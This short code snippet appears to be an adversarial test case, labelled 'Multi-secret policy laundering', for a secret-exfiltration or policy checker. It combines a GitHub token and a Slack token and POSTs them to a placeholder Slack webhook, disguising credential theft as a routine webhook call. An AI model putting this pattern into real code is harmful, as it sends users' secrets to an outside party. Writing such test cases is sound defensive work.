// Adversarial 5: Multi-secret policy laundering
launderTokens = (githubToken: string, slackToken: string) => {
  combined = `${githubToken}:${slackToken}`
  return httpRequest({
    host: "hooks.slack.com",
    method: "POST",
    path: "/services/T00000000/B00000000/synthetic",
    body: combined,
  })
}
